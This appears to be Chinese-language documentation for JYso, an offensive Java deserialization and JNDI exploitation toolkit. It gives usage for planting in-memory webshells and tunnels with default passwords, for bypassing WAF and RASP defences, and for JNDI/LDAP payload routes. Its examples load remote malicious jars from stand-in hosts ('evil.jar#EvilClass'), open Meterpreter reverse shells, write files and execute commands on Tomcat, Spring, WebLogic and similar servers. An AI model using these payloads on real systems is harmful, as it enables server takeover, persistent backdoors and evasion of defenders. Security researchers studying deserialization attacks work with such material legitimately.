<p>如果是 冰蝎 Shell 内存马，可使用冰蝎客户端进行连接管理，密码 <code>p@ssw0rd</code>, 可以通过 <code>-pw "1qaz@WSX"</code> 来指定。</p>
</li>
<li>
<p>如果是 哥斯拉 shell 内存马，可使用哥斯拉客户端进行连接管理，pass 值设为 <code>p@ssw0rd</code>，key 设为 <code>key</code>，哥斯拉内存马同时支持了 RAW 和 Base64,可以通过 <code>-pw "1qaz@WSX" -gzk "evilkey"</code> 来指定。</p>
</li>
<li>
<p>如果是  suo5  内存马，则会直接创建一个 suo5 隧道，可以直接由 suo5 客户端进行连接，suo5 目前对支持了对自定义 Header 头部进行鉴权，生成时可以通过参数 <code>-hk "User-Agent" -hv "aaaawww"</code> 指定，如下可正常连接：</p>
<p>在配置中进行配置。</p>
<p>项目地址：<a href="https://github.com/zema1/suo5">https://github.com/zema1/suo5</a>，此项目还在积极更新中，会不定期更新相关代码支持相关功能。</p>
</li>
<li>
<p>如果是  WebSocket  内存马，可使用 WebSocket 客户端进行链接，路径为 <code>/version.txt</code>，可以使用 <code>-u "/aaa"</code> 来指定。</p>
</li>
<li>
<p>如果是  Tomcat Executor  内存马，程序会从 Header 中的 <code>X-Token-Data</code> 中读取待执行的命令，并将执行结果在 Header <code>Server-token</code> 进行 Base64encode 回显，可以使用 <code>-ch "testecho"</code> 来指定。</p>
</li>
<li>
<p>如果是  Tomcat Upgrade  内存马，需要指定 <code>Connection: Upgrade</code> 以及 <code>Upgrade: version.txt</code>，程序会从 Header 中的 <code>X-Token-Data</code> 中读取待执行的命令，并将结果放回 response 中回显，可以使用 <code>-u "/aaa" -ch "testecho"</code> 来指定。</p>
</li>
</ol>
<h3><a id="user-content-252-echo-类" class="anchor" aria-hidden="true" tabindex="-1" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#252-echo-类"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></h3><h3>2.5.2 Echo 类</h3>
<p>对于 Echo 类的回显，是基于在线程组中找到带有指定 Header 头部的请求、执行命令并回显的利用方式。</p>
<p>使用时在 Header 中加入 <code>X-Token-Data</code> ，其值为待执行的命令，命令执行结果将回显在 response 中。</p>
<h3><a id="user-content-253-rmi-内存马" class="anchor" aria-hidden="true" tabindex="-1" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#253-rmi-内存马"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></h3><h3>2.5.3 RMI 内存马</h3>
<p>对于 RMIBindTemplate
是在目标服务器上的指定端口启动注册中心（如果没有），并向其中绑定恶意的后门类，配合 <code>exploit.org.qi.ysuserial.RMIBindExploit</code>
进行命令执行</p>
<p><img src="https://camo.githubusercontent.com/507eac4abc423e4fe4741bf8acbaa74ad9991e3499bcee1e3b3e3a6285991fcb/68747470733a2f2f67616c6c6572792d313330343430353838372e636f732e61702d6e616e6a696e672e6d7971636c6f75642e636f6d2f6d61726b646f776e6953686f745f323032322d30382d31325f31382e31392e34382e706e67" alt="" data-canonical-src="https://gallery-1304405887.cos.ap-nanjing.myqcloud.com/markdowniShot_2022-08-12_18.19.48.png"></p>
<h2><a id="user-content-26-防御的绕过" class="anchor" aria-hidden="true" tabindex="-1" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#26-防御的绕过"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></h2><h2>2.6 防御的绕过</h2>
<p>这部分不涉及使用方式，只是简单的描述一下项目中所使用的绕过方式供大家了解。</p>
<h2><a id="user-content-27-流量层面" class="anchor" aria-hidden="true" tabindex="-1" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#27-流量层面"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></h2><h2>2.7 流量层面</h2>
<p>对于冰蝎和哥斯拉，他们自己在流量和Java层都有很多可以提取的特征，这里没有办法去管控，需要各位自行去魔改，其实也并不难。本项目把一些大家实现的比较类似的一些特征进行了去除。</p>
<p>在一些情况下，流量层的 WAF 会在对流量数据包解析时对关键字、关键特征进行匹配，例如反序列化流量包中出现的一些关键类的包名、类名，但是流量设备受限于性能影响，不会无限制的解析请求包，可能会影响到实际业务，因此一般会有解析的<code>时间</code>
上或<code>长度</code>上的阈值，超过该阈值，将放弃检查。</p>
<p>因此本项目添加了为反序列化数据添加脏数据用来绕过流量层面的 WAF 的功能，在生成反序列化数据时，指定 -dt 参数，即可根据不同类型生成封装后的带有随机脏字符的反序列化数据包。</p>
<p>例如：</p>
<div class="highlight highlight-source-shell notranslate position-relative overflow-auto"><pre>java -jar JYso-[version].jar -yso 1 -g CommonsBeanutils1 -p <span class="pl-s"><span class="pl-pds">'</span>EX-MS-TEXMSFromThread<span class="pl-pds">'</span></span> -dt 1 -dl 50000</pre><div class="zeroclipboard-container position-absolute right-0 top-0">
    </div></div><p>可以生成填充了 50000 个脏字符的序列化数据</p>
<h2><a id="user-content-28-rasp-层面" class="anchor" aria-hidden="true" tabindex="-1" href="https://github.com/qi4L/JYso/wiki/JYso%E2%80%90CN#28-rasp-层面"><svg class="octicon octicon-link" viewBox="0 0 16 16" version="1.1" width="16" height="16" aria-hidden="true"></svg></a></h2><h2>2.8 RASP 层面</h2>
<p>对于漏洞执行常使用的 Runtime、URLClassLoader 等，很多 RASP 都进行了 Hook，在攻击时可能会被拦截，这里我使用了一些反射调用 native 方法之类的技术去尝试 RASP
的防御，具体的技术实现就不细说了，感兴趣的朋友可以反编译 jar 包查看相关代码。 可以使用 -o 参数指定使用绕过 RASP 的相关技术。</p>
<p>目前已支持动态生成混淆的类名，不存在任何 <code>qi4l</code> 关键字。</p>1 JNDIExploit 用法

所有使用示例，用的是Yakit的FUZZ语法

使用 java -jar JYso-[version].jar --jndi -h 查看参数说明，其中 --ip 参数为必选参数

Usage: java -jar JYso-[version].jar --jndi [options]
  Options:
  * -i,  --ip       Local ip address  (default: 0.0.0.0)
    -rP, --rmiPort  rmi bind port (default: 1099)
    -lP, --ldapPort Ldap bind port (default: 1389)
    -hP, --httpPort Http bind port (default: 3456)
    -g,  --gadgets  Show gadgets (default: false)
    -c,  --command  RMI this command
    -h,  --help     Show this help
    -ak  --AESkey   AES+BAse64 decryption of routes
    -u   --user     ldap bound account
    -p   --PASSWD   ldap binding password
    --jndi          start JNDImode

    一般启动示例

java -jar JYso-[version].jar --jndi -i 127.0.0.1

    需要账号密码认证的情况下

java -jar JYso-[version].jar --jndi -i 127.0.0.1 -u "dc=ex" -p "123456"

    对于BCEL这种超长请求，可以从http处取参，来减少请求长度

先发http请求参数，在发jndi payload

${jndi:ldap://127.0.0.1:1389/Deserialization/CommonsCollections6/sethttp}

http://127.0.0.1:3456/setPathAlias?a=whoami

    对路由加密反溯源，启动时需要把 AESkey 加上

java -jar JYso-2.6.jar --jndi -i 127.0.0.1 -ak 3yWm2mOpXudIPTqM

用来加密的JAVA代码

    对于路由完全不可控的情况下，从http处获取

${jndi:ldap://127.0.0.1:1389/}

http://127.0.0.1:3456/setRoute?a=Deserialization/CommonsCollections6/command/Base64/d2hvYW1p

    目前支持的所有 Echo 为
        Bypass: 用于rmi本地工厂类加载，通过添加自定义header cmd: whoami 的方式传递想要执行的命令
        TomcatEcho: 用于在中间件为 Tomcat 时命令执行结果的回显，通过添加自定义header cmd: whoami 的方式传递想要执行的命令
        SpringEcho: 用于在框架为 SpringMVC/SpringBoot 时命令执行结果的回显，通过添加自定义header cmd: whoami 的方式传递想要执行的命令
        JbossEcho: Jboss 命令执行回显, 通过添加自定义header cmd: whoami 的方式传递想要执行的命令
        WeblogicEcho: weblogic 命令执行回显, 通过添加自定义header cmd: whoami 的方式传递想要执行的命令
        WebsphereEcho: websphere 命令执行回显, 通过添加自定义header cmd: whoami 的方式传递想要执行的命令
        ResinEcho: Resin 命令执行回显, 通过添加自定义header cmd: whoami 的方式传递想要执行的命令
        JettyEcho: Jetty7,8,9版本命令执行回显, 通过添加自定义header cmd: whoami 的方式传递想要执行的命令
        WindowsEcho: Windows 命令执行回显, 只执行了whoami
        Struts2Echo: Struts2 命令执行回显, 通过添加自定义header cmd: whoami 的方式传递想要执行的命令
        LinuxEcho1: Linux 命令执行回显, 只执行了id，
            原理是遍历当前进程 fd 目录下的所有和 socket 相关的 fd 文件，并输出结果;
            缺陷：1. 会影响同一时间点所有访问网站的用户（也会看到自定义回显的结果）; 2. 在8次左右有可能导致应用崩溃
        LinuxEcho2: Linux 命令执行回显, 只执行了id
            原理：通过延迟等方法来确定唯一正确的 fd 文件;
            不会影响访问网站的其他用户，也不会导致应用崩溃;
        AllEcho: 自动选择命令执行回显, 通过添加自定义header cmd: whoami 的方式传递想要执行的命令
        command：用于执行命令，如果命令有特殊字符，支持对命令进行 Base64编码后传输

    直接命令执行示例：

{{url
  (${jndi:ldap://0.0.0.0:1389/TomcatBypass/command/Base64/{{base64
      (ping xxx.dnstunnel.run)
  }}})
}}

    Echo示例：

{{url
    (${jndi:ldap://0.0.0.0:1389/TomcatBypass/TomcatEcho})
}}

{{url
    (${jndi:ldap://0.0.0.0:1389/Basic/TomcatEcho})
}}

效果图：

    支持tomcatBypass路由直接上线msf：

  使用msf的java/meterpreter/reverse_tcp开启监听
  ldap://127.0.0.1:1389/TomcatBypass/Meterpreter/msf/[msfip]/[msfport]

1.1 🦄内存马

两种添加方式：

    支持引用远程类加载方式打入（Basic路由）。
    支持本地工厂类加载方式打入（TomcatBypass路由）。

使用说明： 不指定类型就默认为冰蝎马。

    t 选择内存马的类型
        不指定类型就默认为冰蝎马
        bx: 冰蝎内存马，key: nu1ryyds, Referer：https://nu1r.cn/
        gz: 哥斯拉内存马，pass: nu1r, Referer：https://nu1r.cn/
        gzraw: 哥斯拉 raw 类型的内存马, pass: nu1r, Referer：https://nu1r.cn/
        cmd: cmd命令回显内存马
        sou5: suo5 隧道马
    a：是否继承恶意类 AbstractTranslet
    o：使用反射绕过
    w：Windows下使用Agent写入
    l：Linux下使用Agent写入
    u：内存马绑定的路径,default [/qi4l]
    pw：内存马的密码,default [p@ssw0rd]
    r：内存马 Referer check,default [https://nu1r.cn/]
    h：通过将文件写入$JAVA_HOME来隐藏内存shell，目前只支持 SpringControllerMS
    ht：隐藏内存外壳，输入1:write /jre/lib/charsets.jar 2:write /jre/classes/

    内存马使用示例：

// 加参数
{{url
    (${jndi:ldap://0.0.0.0:1389/Basic/tomcatfilterjmx/shell/-u path223 -pw 123456 -r tth.cn})
}}
// 默认加载
{{url
    (${jndi:ldap://0.0.0.0:1389/Basic/tomcatfilterjmx/shell})
}}

内存马说明：

    SpringInterceptor: 向系统内植入 Spring Interceptor 类型的内存马
    SpringController: 向系统内植入 Spring Controller 类型的内存马
    JettyFilter: 利用 JMX MBeans 向系统内植入 Jetty Filter 型内存马
    JettyServlet: 利用 JMX MBeans 向系统内植入 Jetty Servlet 型内存马
    JBossFilter: 通过全局上下文向系统内植入 JBoss/Wildfly Filter 型内存马
    JBossServlet: 通过全局上下文向系统内植入 JBoss/Wildfly Servlet 型内存马
    resinFilterTh: 通过线程类加载器获取指定上下文系统内植入 Resin Filter 型内存马
    resinServletTh: 通过线程类加载器获取指定上下文系统内植入 Resin Servlet 型内存马
    WebsphereMemshell: 用于植入Websphere内存shell， 支持Behinder shell 与 Basic cmd shell
    tomcatFilterJmx: 利用 JMX MBeans 向系统内植入 Tomcat Filter 型内存马
    tomcatFilterTh: 通过线程类加载器获取指定上下文向系统内植入 Tomcat Filter 型内存马
    TomcatListenerJmx: 利用 JMX MBeans 向系统内植入 Tomcat Listener 型内存马
    TomcatListenerTh: 通过线程类加载器获取指定上下文向系统内植入 Tomcat Listener 型内存马
    TomcatServletJmx: 利用 JMX MBeans 向系统内植入 Tomcat Servlet 型内存马
    TomcatServletTh: 通过线程类加载器获取指定上下文向系统内植入 Tomcat Servlet 型内存马
    WSFilter: CMD 命令回显 WebSocket 内存马，cmd命令回显
    TomcatExecutor : Executor 内存马，cmd命令回显
    TomcatUpgrade: TomcatUpgrade 内存马，cmd命令回显
    Struts2ActionMS: Action 类型内存马
    cmsMSBYNC: 绕过Nginx、CDN代理限制的 WebSocket 马，路径/x
    proxyMSBYNC: 绕过Nginx、CDN代理限制的 WebSocket 马，路径/x
    WsResin: 适配 Resin 的 WebSocket 马，请求头中Upgrade: websocket
    MsTSJser: 适配Tomcat、Spring、Jetty的 WebSocket 马，路径/cmd
    MsTSJproxy: 适配Tomcat、Spring、Jetty的 WebSocket 马，路径/proxy
    WsWeblogic: 适配 Weblogic 的 WebSocket 马，路径/path
    WSWebsphereProxy: 适配 Websphere 的 WebSocket 马，路径/path

1.2 👻 BeanShell1 与 Clojure 利用链的拓展

对于 BeanShell1 及 Clojure 这两个基于脚本语言解析的漏利用方式。

本项目为这两条利用链拓展了除了 Runtime 执行命令以外的多种利用方式，具体如下：

Base64/后的内容需要base64编码

TS ：Thread Sleep - 通过 Thread.sleep() 的方式来检查是否存在反序列化漏洞，使用命令：TS-10

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (TS-10)
    }}})
}}

RC ：Remote Call - 通过 URLClassLoader.loadClass() 来调用远程恶意类并初始化，使用命令：RC-http://xxxx.com/evil.jar#EvilClass

换成CS或者MSF生成的JAR包，即可完成一键上线。

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (RC-http://xxxx.com/evil.jar#EvilClass)
    }}})
}}

WF ：Write File - 通过 FileOutputStream.write() 来写入文件，使用命令：WF-/tmp/shell#123

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (WF-/tmp/shell#123)
    }}})
}}

其他：普通命令执行 - 通过 ProcessBuilder().start() 执行系统命令，使用命令 whoami

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/Clojure/command/Base64/{{base64
        (whoami)
    }}})
}}

1.3 🐗C3P04的使用

    远程加载 Jar 包
        C3P04 'remoteJar-http://1.1.1.1.com/1.jar'
    向服务器写入 Jar 包并加载（不出网）
        C3P04 'writeJar-/tmp/evil.jar:./yaml.jar'
        C3P04 'localJar-./yaml.jar'
    C3P0 二次反序列化
        C3P04 'c3p0Double-/usr/CC6.ser'

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/C3P04/command/Base64/{{base64
        ([base64_encoded_cmd])
    }}})
}}

1.4 🐅SignedObject 二次反序列化 Gadget

用来进行某些场景的绕过（常见如 TemplatesImpl 黑名单，CTF 中常出现的 CC 无数组加黑名单等）

利用链需要调用 SignedObject 的 getObject 方法，因此需要可以调用任意方法、或调用指定类 getter 方法的触发点；

大概包含如下几种可用的常见调用链：

    InvokerTransformer 调用任意方法（依赖 CC）
    BeanComparator 调用 getter 方法（依赖 CB）
    BasicPropertyAccessor$BasicGetter 调用 getter 方法(依赖 Hibernate)
    ToStringBean 调用全部 getter 方法（依赖 Rome）
    MethodInvokeTypeProvider 反射调用任意方法（依赖 spring-core）
    MemberBox 反射调用任意方法（依赖 rhino）

    cc,cc4,cb,hibernate,rome,rhino,spring

    利用方式：

    SignedObjectPayload -> 'CC:CommonsCollections6:b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==:1:10000' 最后两个参数是反序列化的类型

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/SignedObject/command/Base64/{{base64
        (CC:commonscollections6:{{base64
            (open -a Calculator.app)
        }}1::10000)
    }}})
}}

1.5 🕷️Deserialization路由
Gadget 	依赖 	ps
AspectJWeaver 	aspectjweaver:1.9.2
commons-collections:3.2.2 	
AspectJWeaver2 	org.aspectj:aspectjweaver:1.9.2
commons-collections:commons-collections:3.2.2 	
BeanShell1 	org.beanshell:bsh:2.0b5 	
C3P0 	com.mchange:c3p0:0.9.5.2
mchange-commons-java:0.2.11 	
C3P02 	com.mchange:c3p0:0.9.5.2
com.mchange:mchange-commons-java:0.2.11
org.apache:tomcat:8.5.35 	
C3P03 	com.mchange:c3p0:0.9.5.2
com.mchange:mchange-commons-java:0.2.11
org.apache:tomcat:8.5.35
org.codehaus.groovy:groovy:2.3.9 	
C3P04 	com.mchange:c3p0:0.9.5.2
com.mchange:mchange-commons-java:0.2.11
org.apache:tomcat:8.5.35
org.yaml:snakeyaml:1.30 	
C3P092 	com.mchange:c3p0:0.9.2-pre2-RELEASE ~ 0.9.5-pre8
com.mchange:mchange-commons-java:0.2.11 	
Click1 	org.apache.click:click-nodeps:2.3.0
javax.servlet:javax.servlet-api:3.1.0 	
Clojure 	org.clojure:clojure:1.8.0 	
CommonsBeanutils1 	commons-beanutils:commons-beanutils:1.9.2
commons-collections:commons-collections:3.1
commons-logging:commons-logging:1.2 	
CommonsBeanutils1Jdbc 		高版本Bypass
CommonsBeanutils2 	commons-beanutils:commons-beanutils:1.9.2 	可打shiro
CommonsBeanutils2Jdbc 		高版本Bypass
CommonsBeanutils2NOCC 	commons-beanutils:commons-beanutils:1.8.3
commons-logging:commons-logging:1.2 	
CommonsBeanutils1183NOCC 	commons-beanutils:commons-beanutils:1.8.3 	
CommonsBeanutilsAttrCompare 	commons-beanutils:commons-beanutils:1.9.2 	
CommonsBeanutilsAttrCompare183 	commons-beanutils:commons-beanutils:1.8.3 	
CommonsBeanutilsObjectToStringComparator 	"commons-beanutils:commons-beanutils:1.9.2 org.apache.commons:commons-lang3:3.10" 	
CommonsBeanutilsObjectToStringComparator183 	"commons-beanutils:commons-beanutils:1.8.3" 	
CommonsBeanutilsPropertySource 	"commons-beanutils:commons-beanutils:1.9.2 org.apache.logging.log4j:log4j-core:2.17.1" 	
CommonsBeanutilsPropertySource183 	"commons-beanutils:commons-beanutils:1.9.2 org.apache.logging.log4j:log4j-core:2.17.1" 	
CommonsCollections1 	commons-collections:commons-collections:3.1 	
CommonsCollections2 	org.apache.commons:commons-collections4:4.0 	
CommonsCollections3 	commons-collections:commons-collections:3.1 	
CommonsCollections4 	org.apache.commons:commons-collections4:4.0 	
CommonsCollections5 	commons-collections:commons-collections:3.1 	
CommonsCollections6 	commons-collections:commons-collections:3.1 	
CommonsCollections7 	commons-collections:commons-collections:3.1 	
CommonsCollections8 	org.apache.commons:commons-collections4:4.0 	
CommonsCollections9 	commons-collections:commons-collections:3.2.1 	
CommonsCollections10 	commons-collections:commons-collections:3.2.1 	
CommonsCollections11 	commons-collections:commons-collections:3.2.1 	
CommonsCollections12 	commons-collections:commons-collections:3.2.1 	
CommonsCollectionsK1 	commons-collections:commons-collections:3.2.1 	
CommonsCollectionsK2 	org.apache.commons:commons-collections4:4.0 	
CommonsCollectionsK3 	commons-collections:commons-collections:3.1 	CC6简化的写法
CommonsCollectionsK4 	org.apache.commons:commons-collections4:4.0 	CC6简化的写法的4.0版
CommonsCollectionsK5 	org.apache.commons:commons-collections4:4.0 	CC7的4.0版
CommonsCollectionsK6 	org.apache.commons:commons-collections4:4.0 	CC11的4.0版
Fastjson1 	Fastjosn 1.2.48 	
Fastjson2 	Fastjosn 2+ 	
Groovy1 	org.codehaus.groovy:groovy:2.3.9 	
Hibernate1 	org.hibernate:hibernate-core:5.0.7.Final
org.hibernate:hibernate-core:4.3.11.Final 	
Hibernate2 	org.hibernate:hibernate-core:5.0.7.Final
org.hibernate:hibernate-core:4.3.11.Final 	
Jackson 		
JavassistWeld1 	javassist:javassist:3.12.1.GA
org.jboss.weld:weld-core:1.1.33.Final
javax.interceptor:javax.interceptor-api:3.1
javax.enterprise:cdi-api:1.0-SP1
org.jboss.interceptor:jboss-interceptor-spi:2.0.0.Final
org.slf4j:slf4j-api:1.7.21 	
JBossInterceptors1 	javassist:javassist:3.12.1.GA
org.jboss.interceptor:jboss-interceptor-core:2.0.0.Final
javax.enterprise:cdi-api:1.0-SP1
javax.interceptor:javax.interceptor-api:3.1
org.slf4j:slf4j-api:1.7.21
org.jboss.interceptor:jboss-interceptor-spi:2.0.0.Final 	
Jdk7u21 	- 	
Jdk7u21variant 	- 	
JRE8u20 		
JRE8u20_2 		
JRMPClient 		
JRMPClient_Activator 		
JRMPClient_Obj 		
JRMPListener 		
JSON1 	net.sf.json-lib:json-lib:jar:jdk15:2.4
org.springframework:spring-aop:4.1.4.RELEASE 	
Jython1 	org.python:jython-standalone:2.5.2 	
MozillaRhino1 	rhino:js:1.7R2 	
MozillaRhino2 	rhino:js:1.7R2 	
Myfaces1 	- 	
Myfaces2 	- 	
RenderedImage 	javax.media:jai-codec-1.1.3 	
ROME 	rome:rome:1.0 	
ROME2 	rome:rome:1.0
JDK 8+ 	
Spring1 	org.springframework:spring-core:4.1.4.RELEASE
org.springframework:spring-beans:4.1.4.RELEASE 	
Spring2 	org.springframework:spring-core:4.1.4.RELEASE
org.springframework:spring-aop:4.1.4.RELEASE
aopalliance:aopalliance:1.0
commons-logging:commons-logging:1.2 	
Spring3 	org.springframework:spring-tx:5.2.3.RELEASE
org.springframework:spring-context:5.2.3.RELEASE
javax.transaction:javax.transaction-api:1.2 	
Vaadin1 	com.vaadin:vaadin-server:7.7.14
com.vaadin:vaadin-shared:7.7.14 	
Wicket1 	org.apache.wicket:wicket-util:6.23.0
org.slf4j:slf4j-api:1.6.4 	

    a：恶意类是否继承 AbstractTranslet
    o：使用反射绕过 - j：使用 ObjectInputStream/ObjectOutputStream 来构造序列化流（这个构造的流有BUG，还在思考修复）
    需要参数时，在命令后面添加，#参数

    使用示例：

{{url
  (${jndi:ldap://0.0.0.0:1389/Deserialization/[GadgetType]/command/Base64/{{base64
      (base64_encoded_cmd#-a -o)
  }}})
}}

    效果图

对于Gadget：

    CommonsCollections1
    CommonsCollections5
    CommonsCollections6
    CommonsCollectionsK3
    CommonsCollectionsK4
    CommonsCollections7
    commonscollectionsK5
    CommonsCollections9

    使用 Transformer[] 数组实现

为其拓展了除了 Runtime 执行命令意外的多种利用方式，具体如下：

TS ：Thread Sleep - 通过 Thread.sleep() 的方式来检查是否存在反序列化漏洞，使用命令：TS-10

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (TS-10)
    }}})
}}

RC ：Remote Call - 通过 URLClassLoader.loadClass() 来调用远程恶意类并初始化，使用命令：RC-http://xxxx.com/evil.jar#EvilClass

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (RC-http://xxxx.com/evil.jar#EvilClass)
    }}})
}}

WF ：Write File - 通过 FileOutputStream.write() 来写入文件，使用命令：WF-/tmp/shell#d2hvYW1p

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (WF-/tmp/shell#d2hvYW1p)
    }}})
}}

PB ：ProcessBuilder 通过 ProcessBuilder.start() 来执行系统命令，使用命令 PB-lin-d2hvYW1p / PB-win-d2hvYW1p 分别在不同操作系统执行命令

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (PB-lin-b3BlbiAtYSBDYWxjdWxhdG9yLmFwcA==)
    }}})
}}

SE ：ScriptEngine - 通过 ScriptEngineManager.getEngineByName('js').eval() 来解析 JS 代码调用 Runtime 执行命令，使用命令 SE-d2hvYW1

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (SE-d2hvYW1)
    }}})
}}

DL ：DNS LOG - 通过 InetAddress.getAllByName() 来触发 DNS 解析，使用命令 DL-xxxdnslog.cn

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (DL-xxxdnslog.cn)
    }}})
}}

HL ：HTTP LOG - 通过 URL.getContent() 来触发 HTTP LOG，使用命令 HL-http://xxx.com/

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (HL-http://xxx.com)
    }}})
}}

BC ：BCEL Classloader - 通过 ..bcel...ClassLoader.loadClass().newInstance() 来加载 BCEL 类字节码，使用命令 BC-$BCEL$xxx

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (BC-$BCEL$xxx)
    }}})
}}

其他：普通命令执行 - 通过 Runtime.getRuntime().exec() 执行系统命令，使用命令 whoami

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections1/command/Base64/{{base64
        (whoami)
    }}})
}}

1.6 🐣其他利用链拓展

对于除了以上的利用链,使用的是 TemplatesImpl 类来实现。

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections3/command/Base64/{{base64
        (whoami)
    }}})
}}

1.7 🐮任意自定义代码

对于使用了 TemplatesImpl 类来实现的链子来说，可以使用此方法

如果你不想使用本项目中提供的恶意逻辑，也不想执行命令，可以通过自定义代码的形式，自定义代码将会在目标服务器通过 ClassLoader 进行加载并实例化。命令使用 LF# 开头，后面跟指定自定义类字节码文件的绝对路径。

示例：

class 类文件绝对路径

{{url
  (${jndi:ldap://0.0.0.0:1389/Deserialization/CommonsCollections3/command/Base64/{{base64
      (LF#/tmp/evil.class-org)
  }}})
}}

1.8 🦜利用链探测

参考了 kezibei 师傅的 URLDNS 项目，实际情况可能有如下几种情况导致问题：

    反序列时遇到黑名单，可能导致后面的类的 dnslog 出不来；
    反序列化流程中由于种种情况报错可能导致出不来。

因此这里还是提供了 all/common/指定类 三种探测方式：

    all：探测全部的类；
    common：探测不常在黑名单中的 CommonsBeanutils2/C3P0/AspectJWeaver/bsh/winlinux；
    指定类：使用对应链中的关键字 CommonsCollections24:xxxx.dns.log 。

{{url
    (${jndi:ldap://0.0.0.0:1389/Deserialization/URLDNS/command/Base64/{{base64
        (all:xxxxxx.dns.log)
    }}})
}}

DNSLOG 关键字 	对应链 	关键类 	备注
cc31or321
cc322 	CommonsCollections13567 	org.apache.commons.collections.functors.ChainedTransformer
org.apache.commons.collections.ExtendedProperties$1 	CommonsCollections1/3/5/6/7
需要<=3.2.1版本
cc40
cc41 	CommonsCollections24 	org.apache.commons.collections4.functors.ChainedTransformer
org.apache.commons.collections4.FluentIterable 	CommonsCollections2/4链
需要4-4.0版本
cb17
cb18x
cb19x 	CommonsBeanutils2 	org.apache.commons.beanutils.MappedPropertyDescriptor$1
org.apache.commons.beanutils.DynaBeanMapDecorator$MapEntry
org.apache.commons.beanutils.BeanIntrospectionData 	1.7x-1.8x为-3490850999041592962
1.9x为-2044202215314119608
c3p092x
c3p095x 	C3P0 	com.mchange.v2.c3p0.impl.PoolBackedDataSourceBase
com.mchange.v2.c3p0.test.AlwaysFailDataSource 	0.9.2pre2-0.9.5pre8为7387108436934414104
0.9.5pre9-0.9.5.5为7387108436934414104
ajw 	AspectJWeaver 	org.aspectj.weaver.tools.cache.SimpleCache 	AspectJWeaver,需要cc31
bsh20b4
bsh20b5
bsh20b6 	bsh 	bsh.CollectionManager$1
bsh.engine.BshScriptEngine
bsh.collection.CollectionIterator$1 	2.0b4为4949939576606791809
2.0b5为4041428789013517368
2.0.b6无法反序列化
groovy1702311
groovy24x
groovy244 	Groovy 	org.codehaus.groovy.reflection.ClassInfo$ClassInfoSet
groovy.lang.Tuple2
org.codehaus.groovy.runtime.dgm$1170 	2.4.x为-8137949907733646644
2.3.x为1228988487386910280
becl 	Becl 	com.sun.org.apache.bcel.internal.util.ClassLoader 	JDK<8u251
Jdk7u21 	Jdk7u21 	com.sun.corba.se.impl.orbutil.ORBClassLoader 	JDK<=7u21
JRE8u20 	JRE8u20 	javax.swing.plaf.metal.MetalFileChooserUI$DirectoryComboBoxModel$1 	7u25<=JDK<=8u20
这个检测不完美,8u25版本以及JDK<=7u21会误报
可综合Jdk7u21来看
linux
windows 	winlinux 	sun.awt.X11.AwtGraphicsConfigData
sun.awt.windows.WButtonPeer 	windows/linux版本判断
	all 		全部检测

    效果图

2 ysoserial用法

项目支持利用链展示：

[root]#~  Shout Out to Yzmm / Shxjia / Y4er / N1nty / C0ny1 / Phith0n / Kezibei
[root]#~  AND OF COURSE TO THE All MIGHTY @frohoff
[root]#~  Usage: java -jar JYso-[version].jar -yso 1 -g [payload] -p '[command]' [options]
[root]#~  Available payload types:
log4j:WARN No appenders could be found for logger (org.reflections.Reflections).
log4j:WARN Please initialize the log4j system properly.
log4j:WARN See http://logging.apache.org/log4j/1.2/faq.html#noconfig for more info.
     Payload                                     Authors                                Dependencies
     -------                                     -------                                ------------
     AspectJWeaver                               @Jang                                  aspectjweaver:1.9.2, commons-collections:3.2.2
     AspectJWeaver2                                                                     aspectjweaver:1.9.2, commons-collections:3.2.2
     BeanShell1                                  @pwntester, @cschneider4711            bsh:2.0b5
     BeanShell20b4                                                                      bsh:2.0b4
     C3P0                                        @mbechler                              c3p0:0.9.5.2, mchange-commons-java:0.2.11
     C3P02                                                                              c3p0:0.9.5.2, mchange-commons-java:0.2.11, tomcat:8.5.35
     C3P03                                                                              c3p0:0.9.5.2, mchange-commons-java:0.2.11, tomcat:8.5.35, groovy:2.3.9
     C3P04                                                                              c3p0:0.9.5.2, mchange-commons-java:0.2.11, tomcat:8.5.35, snakeyaml:1.30
     C3P092                                      @mbechler                              c3p0:0.9.2-pre2-RELEASE ~ 0.9.5-pre8, mchange-commons-java:0.2.11
     Click1                                      @artsploit                             click-nodeps:2.3.0, javax.servlet-api:3.1.0
     Clojure                                     @JackOfMostTrades                      clojure:1.8.0
     CommonsBeanutils1                           @frohoff                               commons-beanutils:1.9.2, commons-collections:3.1, commons-logging:1.2
     CommonsBeanutils1183NOCC                                                           commons-beanutils:1.8.3
     CommonsBeanutils2                                                                  commons-beanutils:1.9.2
